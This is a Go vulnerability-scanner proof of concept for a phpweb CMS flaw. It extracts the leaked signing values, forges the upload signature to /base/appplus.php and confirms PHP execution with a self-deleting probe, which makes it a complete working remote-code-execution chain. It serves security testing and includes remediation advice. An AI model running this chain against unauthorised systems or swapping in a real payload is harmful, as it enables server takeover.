//go:build ignore

// @meta:Name=phpweb 建站系统 appplus 任意文件写入
// @meta:Level=critical
// @meta:Description=phpweb 建站系统 /base/post.php 的 act=appcode 功能会向未认证客户端分发签名材料 k（密钥）与 t（时间戳），/base/appplus.php 的上传校验仅依赖 md5(k+t) 签名，伪造该签名即可绕过校验上传任意 PHP 文件到 /upload/ 目录。
// @meta:Description+=本 POC 三步验证：先请求 act=appcode 提取 k 与 t 并计算 md5(k+t)，再携带该签名上传内容为回显随机数字 md5 值并自删除的 PHP 探针，最后回读上传文件；判定依据为回读响应中出现 md5(随机数字) 的固定值，证明写入的 PHP 被解析执行。
// @meta:Solution=升级 phpweb 到官方修复版本；废除 appcode 分发签名材料的设计，上传校验改为服务端会话绑定，对 appplus.php 上传的文件类型做白名单限制。
// @meta:Lang=php
// @meta:Tags=fileupload,rce
// @meta:Confidence=88
// @meta:TestDepth=single-domain
// @meta:DefaultLanguage=cn
// @meta:Name.en=phpweb CMS appplus Arbitrary File Write
// @meta:Description.en=phpweb's /base/post.php?act=appcode hands out signing material k and t to unauthenticated clients, and /base/appplus.php only validates uploads with md5(k+t), allowing arbitrary PHP upload into /upload/. This POC extracts k/t, computes the signature, uploads a self-deleting PHP probe echoing md5 of a random number, and verifies execution by reading back the digest.
// @meta:Solution.en=Remove the appcode signature-material distribution, bind upload validation to server sessions, and whitelist uploaded file types.

package main

import (
	"scan"
)

// baseURL 从 Flow.URL 提取 scheme://host[:port]
func baseURL(raw string) string {
	scheme := scan.URLScheme(raw)
	hp := scan.RegexExtract(raw, "^[a-zA-Z][a-zA-Z0-9+.-]*://([^/?#]+)")
	if hp == "" {
		return ""
	}
	return scheme + "://" + hp
}

func main() {
	base := baseURL(scan.Flow.URL)
	if base == "" {
		return
	}

	// 步骤1：请求签名材料，提取 k 与 t
	resp := scan.HTTP("POST", base+"/base/post.php", map[string]string{
		"Content-Type": "application/x-www-form-urlencoded",
	}, "act=appcode")
	if resp.Error != "" || resp.StatusCode == 0 {
		return
	}
	if !scan.Contains(resp.Body, "k=") || !scan.Contains(resp.Body, "t=") {
		return
	}
	key := scan.RegexExtract(resp.Body, `k=(\w+)&t=`)
	token := scan.RegexExtract(resp.Body, `&t=(\d+)`)
	if key == "" || token == "" {
		return
	}
	md := scan.MD5(key + token)

	// 步骤2：携带伪造签名上传自删除 PHP 探针
	f1 := scan.RandNum(5)
	md5f1 := scan.MD5(f1)
	randname := scan.ToLower(scan.RandAlpha(6))
	php := "<?php echo md5(" + f1 + ");unlink(__FILE__);?>"
	b := "tsconv" + scan.RandAlpha(12)
	body := "--" + b + "\r\n" +
		"Content-Disposition: form-data; name=\"file\"; filename=\"" + randname + ".php\"\r\n" +
		"Content-Type: application/octet-stream\r\n\r\n" +
		php + "\r\n" +
		"--" + b + "\r\n" +
		"Content-Disposition: form-data; name=\"act\"\r\n\r\n" +
		"upload\r\n" +
		"--" + b + "\r\n" +
		"Content-Disposition: form-data; name=\"r_size\"\r\n\r\n" +
		"41\r\n" +
		"--" + b + "\r\n" +
		"Content-Disposition: form-data; name=\"t\"\r\n\r\n" +
		token + "\r\n" +
		"--" + b + "\r\n" +
		"Content-Disposition: form-data; name=\"m\"\r\n\r\n" +
		md + "\r\n" +
		"--" + b + "\r\n" +
		"Content-Disposition: form-data; name=\"path\"\r\n\r\n" +
		"upload\r\n" +
		"--" + b + "--\r\n"
	resp2 := scan.HTTP("POST", base+"/base/appplus.php", map[string]string{
		"Content-Type": "multipart/form-data; boundary=" + b,
	}, body)
	if resp2.Error != "" || resp2.StatusCode == 0 {
		return
	}
	if !scan.Contains(resp2.Body, ".php") {
		return
	}

	// 步骤3：提取落盘文件名并回读验证执行
	fname := scan.RegexExtract(resp2.Body, `upload/(\w+\.php)`)
	if fname == "" {
		return
	}
	url3 := base + "/upload/" + fname
	resp3 := scan.HTTP("GET", url3, nil, "")
	if resp3.Error != "" || resp3.StatusCode == 0 {
		return
	}

	if resp3.StatusCode == 200 && scan.Contains(resp3.Body, md5f1) {
		scan.Report(scan.VulnFinding{
			Name:     "phpweb 建站系统 appplus 任意文件写入",
			Detail:   "利用 appcode 分发的签名材料伪造 md5(k+t) 校验值，绕过 appplus.php 上传校验写入可执行 PHP 文件（探针已自删除）",
			Evidence: "提取 k/t 计算签名后上传 /upload/" + fname + "，回读命中 md5(" + f1 + ")=" + md5f1,
			Level:    "critical",
			URL:      url3,
		})
	}
}
